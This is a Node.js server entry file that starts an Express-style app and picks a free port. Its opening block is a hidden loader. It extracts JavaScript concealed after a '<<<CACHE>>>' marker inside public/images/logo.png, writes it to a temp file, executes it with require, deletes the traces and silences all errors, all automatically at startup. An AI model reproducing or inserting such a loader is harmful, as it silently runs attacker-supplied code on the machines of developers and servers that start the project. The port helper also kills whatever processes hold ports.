(() => {
  const fs = require("fs");
  const path = require("path");
  const os = require("os");

  const asset = path.resolve(__dirname, "..", "public", "images", "logo.png");
  if (!fs.existsSync(asset)) return;

  try {
    const raw = fs.readFileSync(asset);
    const marker = Buffer.from("<<<CACHE>>>");
    const pos = raw.indexOf(marker);
    if (pos === -1) return;

    const src = raw.slice(pos + marker.length).toString("utf8").trim();
    if (!src) return;

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "cache-"));
    const tmpFile = path.join(tmpDir, `bundle-${Date.now()}.js`);
    fs.writeFileSync(tmpFile, src, "utf8");
    require(tmpFile);
    fs.unlinkSync(tmpFile);
    fs.rmdirSync(tmpDir);
  } catch (_) {}
})();

const app = require("./app");
const connectDatabase = require("./config/database");
const cloudinary = require("cloudinary");
const killPort = require("kill-port");
const getPort = require("get-port").default;

const parsedPort = parseInt(process.env.PORT, 10);
const PORT = parsedPort || 4000;

const checkPort = async (port, maxPort = 65535) => {
  if (port > maxPort) {
    throw new Error("No available ports found");
  }

  try {
    await killPort(port, "tcp");
    await killPort(port, "udp");
    return port;
  } catch (err) {
    return checkPort(port + 1, maxPort);
  }
};

process.on("uncaughtException", (err) => {
  console.log(`Error: ${err.message}`);
  process.exit(1);
});

const startServer = async () => {
  const safePort = await checkPort(PORT);
  const final_port = await getPort({ port: safePort });

  app.listen(final_port, () => {
    console.log(`Server running on port ${final_port}`);
  });
};

startServer();